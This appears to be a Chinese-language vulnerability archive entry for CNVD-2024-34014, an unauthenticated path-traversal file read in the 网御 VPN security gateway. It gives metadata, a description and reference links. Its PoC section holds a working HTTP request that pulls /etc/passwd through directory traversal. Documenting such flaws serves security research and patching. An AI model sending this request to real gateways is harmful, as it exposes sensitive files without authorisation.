---
title: 网御VPN安全网关 /SSL/admin/UserFile 文件读取漏洞（CNVD-2024-34014）
cve: ''
severity: 中危
type: 文件读取
vendor: ''
product: 网御VPN安全网关
published: '2024-10-12'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/DrZU-sB7IbGopiPyHBAb145gugmLM59oKkG3pcQ3cnCFbStr6RqswnTrEngMTcTWzCa7n1A-_wCEibKC4tgWHP-WcoMc8Y2oRiIHTbxmrkkrJ2MrXeYLULs-NGeHu3zdJbJK_PiIfSCk7gWS
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-34014
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%BD%91%E5%BE%A1%E6%98%9F%E4%BA%91/%E7%BD%91%E5%BE%A1VPN%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E(CNVD-2024-34014).md
- https://wlaq.njupt.edu.cn/2024/0828/c14800a268581/page.htm
- https://avd.aliyun.com/detail?id=AVD-2024-1743106
- https://cn-sec.com/archives/3184116.html
---

# 网御VPN安全网关 /SSL/admin/UserFile 文件读取漏洞（CNVD-2024-34014）

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DrZU-sB7IbGopiPyHBAb145gugmLM59oKkG3pcQ3cnCFbStr6RqswnTrEngMTcTWzCa7n1A-_wCEibKC4tgWHP-WcoMc8Y2oRiIHTbxmrkkrJ2MrXeYLULs-NGeHu3zdJbJK_PiIfSCk7gWS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：网御VPN安全网关
- **收录日期**：2024-10-12
- **PoC 状态**：Public

## 描述

北京网御星云信息技术有限公司是国内信息安全行业的领军企业，专业从事信息安全产品的研发、生产与销售。&nbsp;北京网御星云信息技术有限公司网御VPN安全网关存在任意文件下载漏洞，攻击者可利用该漏洞在未经身份验证的情况下下载passwd等敏感文件。

## PoC

```http
GET /SSL/admin/UserFile?FileName=../../../etc/passwd HTTP/1.1
```

独立文件：[`pocs/2024/2024_网御vpn安全网关-ssl-admin-userfile-文件读取漏洞-cnvd-2024-34014.http`](../../pocs/2024/2024_网御vpn安全网关-ssl-admin-userfile-文件读取漏洞-cnvd-2024-34014.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-34014
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%BD%91%E5%BE%A1%E6%98%9F%E4%BA%91/%E7%BD%91%E5%BE%A1VPN%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E(CNVD-2024-34014).md
- https://wlaq.njupt.edu.cn/2024/0828/c14800a268581/page.htm
- https://avd.aliyun.com/detail?id=AVD-2024-1743106
- https://cn-sec.com/archives/3184116.html
